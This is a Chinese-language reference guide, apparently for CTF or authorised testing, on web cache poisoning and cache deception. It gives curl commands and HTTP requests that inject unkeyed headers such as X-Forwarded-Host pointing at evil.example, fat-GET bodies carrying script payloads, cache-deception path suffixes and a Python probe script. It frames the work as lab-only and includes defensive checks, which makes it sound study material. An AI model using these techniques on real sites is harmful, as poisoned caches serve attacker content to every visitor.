---
title: Web 缓存投毒与缓存欺骗
categories: ["web"]
topics: ["缓存投毒", "未键化输入", "参数 cloaking", "Fat GET", "缓存欺骗"]
signals: ["X-Forwarded-Host", "X-Cache", "cache key", "cache poisoning", "fat GET"]
load_when: 目标前置 CDN/反向代理且响应头出现缓存命中标志，而请求头或参数会回显进响应时加载
---

# Web 缓存投毒与缓存欺骗

> **适用版本**：与具体 CDN 实现强相关（Cloudflare / Akamai / Fastly / Varnish / Nginx proxy_cache 行为不同）；文中标注「需实测」处必须按目标栈逐条验证，不要照搬版本号或 CVE 编号
> **最后更新**：2026-12-05
> **覆盖**：未键化 header（X-Forwarded-Host/Proto）、参数 cloaking、fat GET、缓存欺骗与投毒的区分、判定方法与危害放大
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：响应里出现缓存命中标志（`X-Cache: HIT`、`CF-Cache-Status`、`Age`、`X-Cache-Lookup`、`Via`），且某个请求头或参数的值会出现在响应体/响应头里而**不参与缓存键**。这构成「未键化输入 → 可回显」的组合，是投毒成立的必要条件。

**5 分钟命令清单**

```bash
export U='https://target.example/index.html'
# 1) 是不是真有缓存
curl -sI "$U" | grep -iE 'x-cache|cf-cache-status|age|via|x-cache-lookup|akamai'
# 2) cache buster 下再取一次，对比 Age 是否变化
curl -sI "$U?cb=$RANDOM" | grep -iE 'x-cache|age'
# 3) 未键化 header 是否回显（最常见的一批）
for h in X-Forwarded-Host X-Forwarded-Proto X-Host X-Forwarded-Scheme X-Original-URL; do
  printf '%-22s ' "$h"
  curl -s -H "$h: cb-$RANDOM.test" "$U" | grep -c 'cb-'
done
# 4) 参数是否被排除在缓存键外（UTM 类常被剥离）
curl -sI "$U?utm_content=zz$RANDOM" | grep -iE 'x-cache|age'
# 5) 是否接受 fat GET（带 body 的 GET）
curl -s -X GET --data 'q=zz' "$U" -o /dev/null -w '%{http_code}\n'
```

| 现象 | 推断 |
| --- | --- |
| 同一 URL 二次请求 `X-Cache: HIT`，`Age` 递增 | 缓存确实生效，具备投毒前提 |
| 注入的 `X-Forwarded-Host` 出现在响应（链接、重定向、CSP） | 未键化 header 回显，投毒候选 |
| `?utm_content=` 不同但命中同一缓存对象 | 参数被剥离出缓存键，可做 cloaking |
| 带 body 的 GET 返回 200 且后续缓存被污染 | fat GET 成立 |
| `Set-Cookie` 与 `Cache-Control: public` 同时出现 | 私有内容被公共缓存，缓存欺骗方向 |
| 只有 `Age` 没有 `X-Cache` | 中间层可能是自建 Varnish/Nginx，需换标志名继续判断 |

## 核心知识点

### 1. 缓存键与未键化输入

缓存键通常 = 方法 + Host + 路径 + 部分查询参数（可配置）；**不在键里的输入**（header、body、部分参数、Cookie 的部分维度）都是未键化输入。判定必须靠「改它 → 命中同一个缓存对象」来证明，不能靠猜。

```http
GET /index.html HTTP/1.1
Host: target.example
X-Forwarded-Host: evil.example      <- 可能不参与缓存键
```

判断口诀：能回显 + 不进缓存键 = 可投毒；只回显但进键 = 只能打自己；不进键但不回显 = 无害。

### 2. 未键化 header 家族

- `X-Forwarded-Host` / `X-Host` / `X-Forwarded-Server`：常被后端拼进绝对 URL、重定向 `Location`、密码重置链接。
- `X-Forwarded-Proto` / `X-Forwarded-Scheme`：影响生成 `https://` 还是 `http://`，也可能触发 301 到攻击者控制的源（需实测，取决于框架实现）。
- `X-Original-URL` / `X-Rewrite-URL`：某些框架用它覆盖请求路径做路由，若前置缓存不感知该 header，就会出现「缓存的是一个路径、返回的是另一个」。
- 处理方式：先用 cache buster 找可缓存资源，再逐个 header 试，观察响应差异，最后去掉 buster 验证污染是否持久留在公共缓存里。

### 3. 参数 cloaking：后端与缓存看到不同的参数

```http
GET /?utm_content=evil&q=1        # 缓存键里没有 utm_content
GET /?q=1&utm_content=evil        # 同上
GET /?q=1;utm_content=evil        # 部分栈把 ; 当普通字符，部分当分隔符
GET /?q=1%00&x=2                  # 编码差异导致解析不一致（需实测）
```

- 被缓存剥离的常见参数：`utm_*`、`gclid`、`fbclid`、`_ga`（各 CDN 默认策略不同）。
- 后端若仍读取这些参数并渲染进页面，污染就会随缓存分发给所有人。
- 判定：同一 cache buster 下只改动被怀疑的参数，看 `Age` 是否从头开始（是新对象）还是继续递增（同一对象）。

### 4. Fat GET：缓存键忽略 body

```http
GET /api/search HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded

q=<script>...</script>
```

- 缓存按「GET + URL」为键，body 被丢弃；后端若仍解析 body 并回显，响应里就带着攻击者内容却被缓存成公共对象。
- 成立条件：后端接受带 body 的 GET 且不拒绝（很多框架和 WAF 默认放行），CDN 不因 body 而改变缓存行为。
- 排查：`curl -X GET --data '...' -v` 看是否 200 且响应体现 body 内容。

### 5. 缓存欺骗 vs 缓存投毒

| 维度 | 缓存投毒 | 缓存欺骗 |
| --- | --- | --- |
| 目标 | 让**公共缓存**存下攻击者可控的内容 | 让**私有内容**被当作公共资源缓存 |
| 典型手法 | 未键化 header、cloaking、fat GET | 路径后缀（`.css`、`.jpg`、`;.js`）、路径规范化差异 |
| 受害者 | 所有访问该 URL 的用户 | 内容原来的所有者（被他人读取） |
| 前置条件 | 输入不进缓存键但会回显 | 缓存规则按后缀/路径判断「是否可缓存」，而源站把它当动态请求 |

欺骗示例（路径后缀让 CDN 认为是静态资源）：

```http
GET /account/profile.css HTTP/1.1     -> CDN 缓存，源站仍返回个人资料页
GET /account/profile%3B.css HTTP/1.1  -> 部分栈按 ; 截断
```

两者可组合：先欺骗让私有内容进缓存，再用投毒覆盖它，把别人的数据变成自己的。

### 6. 危害放大与组合面

- **一次投毒，全网受害**：公共缓存的响应在 TTL 内对所有用户生效，不需要诱导受害者点链接。
- **与 XSS 组合**：投毒一个被缓存的 HTML 页面 → 存储型等效的 XSS，绕过「反射型只影响自己」的评估。
- **与开放重定向组合**：投毒 `Location` 或 HTML 里的链接，钓凭据。
- **与 DoS 组合**：投毒错误页/重定向到自身，造成循环或降级（评估时需明确这是 DoS，不要在生产上验证）。
- **与缓存欺骗组合**：先骗到私有内容，再改 key 分发出去。
- **TTL 决定窗口**：`s-maxage`/`max-age` 越长危害越大；加 `Cache-Control: no-store` 的端点通常不可投毒。

## 攻击链与解题流程

### Step 1 确认缓存存在与命中语义

**目的**：确认「同一 URL 的响应来自中间缓存」而不是每次都回源。
**命令**：

```bash
curl -sI "$U" | grep -iE 'x-cache|age|cf-cache-status'
curl -sI "$U?cb=$RANDOM" | grep -iE 'x-cache|age'
```

**前提**：目标前置 CDN 或反向代理。
**失败分支**：两次都是 `MISS`/`BYPASS` → 该路径不可缓存，换静态资源路径（`/index.html`、`/static/*`、`/favicon.ico`）再试；若 `Age` 恒为 0，可能被 `Set-Cookie` 或 `Vary: *` 强制不回缓存。

### Step 2 枚举未键化输入

**目的**：找出「改了它、缓存对象不变」的维度。
**命令**：

```bash
# 固定 cache buster，只改一个 header，看 Age 是否持续递增（同一对象）
B="cb=$RANDOM"
curl -s -o /dev/null -D - "$U?$B" | grep -i age
curl -s -o /dev/null -D - -H 'X-Forwarded-Host: evil.example' "$U?$B" | grep -i age
```

**前提**：能稳定复现 `HIT`。
**失败分支**：一改 header 就 `MISS` → 说明该 header 参与键（或触发 `Vary`），换其它 header；全部 `MISS` → 换参数维度。

### Step 3 证明回显并构造最小污染

**目的**：让未键化输入真正出现在响应体/响应头。
**命令**：

```bash
curl -s -H 'X-Forwarded-Host: canary-123.example' "$U" | grep -n 'canary-123'
curl -s -D - -H 'X-Forwarded-Host: canary-123.example' "$U" -o /dev/null | grep -i location
```

**前提**：应用有绝对 URL 生成、重定向或错误页回显。
**失败分支**：不回显 → 试 `X-Forwarded-Proto`、`X-Original-URL`、参数 cloaking；也可能只在特定 404/错误页回显。

### Step 4 去掉 buster，验证污染持久性

**目的**：确认污染留在**公共缓存**里，而不是自己的会话里。
**命令**：

```bash
curl -s -H 'X-Forwarded-Host: canary-123.example' "$U" -o /dev/null
sleep 2
curl -s "$U" | grep -c 'canary-123'      # 不带 header 也能看到 => 已投毒
curl -s -H 'Cookie:' "$U" | grep -c 'canary-123'   # 换身份仍然可见
```

**前提**：TTL 内、缓存键确实不含该 header。
**失败分支**：只有带 header 才可见 → 是反射不是投毒；换身份就消失 → 可能命中私有缓存或 `Vary: Cookie`。

### Step 5 评估危害并收敛现场

**目的**：判断影响面（谁受害、持续多久），并避免在真实环境造成持久破坏。
**命令**：

```bash
curl -sI "$U" | grep -iE 'cache-control|age|vary|expires'
```

**前提**：已知 TTL 与可缓存范围。
**失败分支**：TTL 很长且污染内容有害 → 立即停止，向靶场/授权方说明清理方式（改 URL 或 purge），不要在共享环境里反复投毒。

## 常见变体与绕过

- 缓存欺骗后缀：`.css`、`.jpg`、`.ico`、`;.js`、`%3B`、`/..%2f`，目标都是「CDN 认为静态、源站仍动态」。
- 路径规范化差异：`/a/../b`、`//b`、大小写差异、`%2e%2e` 在不同层被归一化到不同路径。
- `Vary` 误用：`Vary: User-Agent` 但实际只按 UA 前缀区分，配合 UA 伪造做定向投毒。
- 响应拆分/头部注入：可控输入进入 `Location` 或头部值，导致 CRLF 或头部覆盖（现代栈大多已修，需实测）。
- 参数解析差异：`?a=1&a=2`（取第一个还是最后一个）、`?a[]=1`、`?a=1;b=2`。
- 未键化 Cookie：某些 CDN 默认不把 Cookie 纳入键，却让后端读取它渲染语言/主题。
- chunked / 压缩差异：同一内容不同 `Content-Encoding` 被缓存成两个对象，可能造成内容错配。
- CDN 特有行为：Cloudflare 的 cache rules、Fastly 的 VCL、Akamai 的 `Pragma` 处理各不相同，**必须按目标栈实测**，不要照搬别人的结论。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 备注 |
| --- | --- | --- |
| curl 8.x | 手动对比请求/响应头 | 用 `-D -` 看完整头 |
| Burp Suite + Param Miner | 自动枚举未键化 header/参数 | 关注 `unkeyed` 提示 |
| httpx | 批量探测缓存标志 | 配合 `-H` 注入候选 header |
| python3 | 复现投毒与验证持久性 | 只用标准库即可 |
| 目标 CDN 官方文档 | 确认缓存键规则 | 版本/行为以文档 + 实测为准 |

### 最小投毒复现脚本

```python
# poison_check.py: 判断某 header 是否未键化且会回显
import sys, time, urllib.request

def get(url, headers=None):
    req = urllib.request.Request(url, headers=headers or {})
    with urllib.request.urlopen(req, timeout=10) as r:
        return r.status, dict(r.headers), r.read(2000).decode("utf-8", "ignore")

def probe(url, header, canary):
    _, h0, b0 = get(url)
    _, h1, b1 = get(url, {header: canary})
    echoed = canary in b1 or canary in str(h1)
    age0 = h0.get("Age", h0.get("age", "?"))
    age1 = h1.get("Age", h1.get("age", "?"))
    return {"header": header, "echoed": echoed, "age_before": age0, "age_after": age1}

if __name__ == "__main__":
    url, header = sys.argv[1], sys.argv[2]
    canary = "canary-%d.example" % int(time.time())
    print(probe(url, header, canary))
```

### 判读表（脚本输出怎么理解）

```text
echoed=True  + Age 递增（同一对象） -> 未键化且回显，投毒候选，进入 Step 4
echoed=True  + Age 归零（新对象）   -> 输入进缓存键，只能影响自己
echoed=False + Age 递增             -> 无害，换下一个维度
echoed=False + Age 归零             -> 该 header 触发 Vary 或直接 MISS
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把反射当投毒 | 自己带 header 能看到污染，换浏览器就没了 | 去掉 header 用新会话请求，仍命中才算投毒 |
| 忘记 cache buster | 一直看的是旧缓存对象 | 每次实验用新的 `?cb=`，并记录 Age 起点 |
| 误判 `Age` 递增含义 | 以为递增就代表未键化 | 递增只说明命中了同一对象，还要配合回显判断 |
| 在有 `Set-Cookie` 的端点上投毒 | 缓存根本不生效 | 先看 `Cache-Control` 与 `Set-Cookie` 是否共存 |
| 盲目照搬 CDN 结论 | 本地复现、线上不成立 | 以目标 CDN 文档 + 自己的对比实验为准 |
| 忽略 TTL | 验证成功但几分钟后失效 | 记录 `max-age`/`s-maxage`，在 TTL 内验证 |
| 在生产环境反复投毒 | 影响真实用户 | 只在授权靶场做，投毒后及时说明清理方式 |

## 进阶方向

- 缓存键探测自动化：对候选 header/参数做「值无关性」聚类，比逐个手工快一个数量级。
- 与 XSS 的衔接：投毒页面上找「被缓存后可持久执行」的注入点，评估从反射到存储的跃迁。
- 与欺骗组合：先构造后缀让私有内容入缓存，再在相邻 key 上投毒，把两者串成一条读取他人数据的链。
- CDN 差异矩阵：把 Cloudflare / Fastly / Akamai / Varnish 的键规则、剥离参数、`Vary` 行为整理成表，按目标栈查表。
- 防御验证：检查 `Cache-Control: private/no-store`、`Vary` 正确性、剥离参数的显式配置，以及源站是否信任来自 CDN 的 `X-Forwarded-*`。

## 参考来源

1. PortSwigger — Web cache poisoning — https://portswigger.net/web-security/web-cache-poisoning（访问于 2026-12-05）
2. PortSwigger Research — Practical Web Cache Poisoning — https://portswigger.net/research/practical-web-cache-poisoning（访问于 2026-12-05）
3. PortSwigger Research — Web Cache Entanglement — https://portswigger.net/research/web-cache-entanglement（访问于 2026-12-05）
4. OWASP WSTG — Testing for Web Cache Poisoning — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/（访问于 2026-12-05）
5. RFC 9111 — HTTP Caching — https://www.rfc-editor.org/rfc/rfc9111.html（访问于 2026-12-05）
6. MDN — Age header — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Age（访问于 2026-12-05）
7. MDN — Vary header — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Vary（访问于 2026-12-05）
8. Cloudflare Docs — Cache behavior / Cache keys — https://developers.cloudflare.com/cache/（访问于 2026-12-05）
